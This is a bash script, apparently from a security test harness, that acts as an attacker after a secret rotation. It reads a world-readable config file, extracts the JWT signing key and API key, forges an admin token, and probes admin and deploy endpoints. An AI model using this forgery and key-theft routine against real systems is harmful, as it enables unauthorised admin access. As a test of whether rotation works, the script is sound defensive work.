#!/usr/bin/env bash
# Inert second attacker pass for the cell-v23 arm, executed AFTER the victim rotates secrets and redeploys.
# The actor re-reads the product-written override file (still 0644, now carrying the rotated values) and uses
# only what is in it; the pre-rotation signing key is supplied via env ONLY to prove it stops working.
# usage: attack-rotation.sh <values-file> <api-host> <api-port> <old-jwt-key>
set -u
VFILE="$1"; APIHOST="$2"; APIPORT="$3"; OLDJWT="$4"
BASE="http://$APIHOST:$APIPORT"
say() { printf '%s\n' "$*"; }
say "ROTATION_ATTACKER_UID=$(id -u)"
if [ -r "$VFILE" ]; then say "ROTATION_LEAK_FILE_READABLE=yes"; else say "ROTATION_LEAK_FILE_READABLE=no"; exit 0; fi
JWTKEY="$(sed -n 's/.*jwtsigningkey: *"\([^"]*\)".*/\1/p' "$VFILE" | head -1)"
APIKEY="$(sed -n 's/.*apikey: *"\([^"]*\)".*/\1/p' "$VFILE" | head -1)"
say "ROTATION_LEAK_JWTKEY_IS_NEW=$([ -n "$JWTKEY" ] && [ "$JWTKEY" != "$OLDJWT" ] && echo yes || echo no)"
say "ROTATION_LEAK_REACQUIRED=yes"
forge() { # $1 signing key
  JWT_KEY="$1" python3 - <<'PY'
import base64, hashlib, hmac, json, os, time
key = os.environ["JWT_KEY"].encode()
def b64(raw):
    return base64.urlsafe_b64encode(raw).rstrip(b"=")
head = b64(json.dumps({"alg": "HS256", "typ": "JWT"}, separators=(",", ":")).encode())
payload = b64(json.dumps({"sub": "attacker", "role": "admin", "tenant": "tenant-a",
                          "iat": int(time.time()), "exp": int(time.time()) + 3600},
                         separators=(",", ":")).encode())
sig = b64(hmac.new(key, head + b"." + payload, hashlib.sha256).digest())
print((head + b"." + payload + b"." + sig).decode())
PY
}
get() {
  curl -s -o /dev/null -w '%{http_code}' --max-time 10 -H "Authorization: Bearer $1" "$BASE/api/me"
}
say "ROTATION_NEW_KEY_FORGED_ADMIN_HTTP=$(get "$(forge "$JWTKEY")")"
say "ROTATION_OLD_KEY_FORGED_ADMIN_HTTP=$(get "$(forge "$OLDJWT")")"
say "ROTATION_LEAKED_APIKEY_AUTOMATION_HTTP=$(curl -s -o /dev/null -w '%{http_code}' --max-time 10 \
  -H "X-Api-Key: $APIKEY" "$BASE/api/automation/deploy")"
say "ROTATION_ATTACK_DONE"
